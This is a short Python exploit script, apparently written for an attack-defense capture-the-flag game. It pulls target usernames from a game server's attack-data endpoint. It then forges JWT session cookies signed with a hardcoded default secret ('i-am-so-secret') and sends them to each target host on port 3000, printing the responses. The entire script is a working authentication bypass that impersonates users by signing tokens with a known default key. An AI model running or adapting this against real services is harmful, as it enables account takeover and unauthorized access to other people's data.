#!/usr/bin/env python3

import sys
import jwt
import requests

HOST = sys.argv[1]
BASE_URL = f'http://{HOST}:3000'

DEFAULT_SECRET_KEY = "i-am-so-secret"

attack_data = requests.get("http://10.10.10.10/api/client/attack_data").json()["duels"][HOST]
for username in attack_data:
    session_cookie = jwt.encode(
        {
            "username": username,
        },
        DEFAULT_SECRET_KEY,
    )
    resp = requests.get(
        BASE_URL,
        cookies={
            "session": session_cookie,
        }
    )
    print(resp.text)
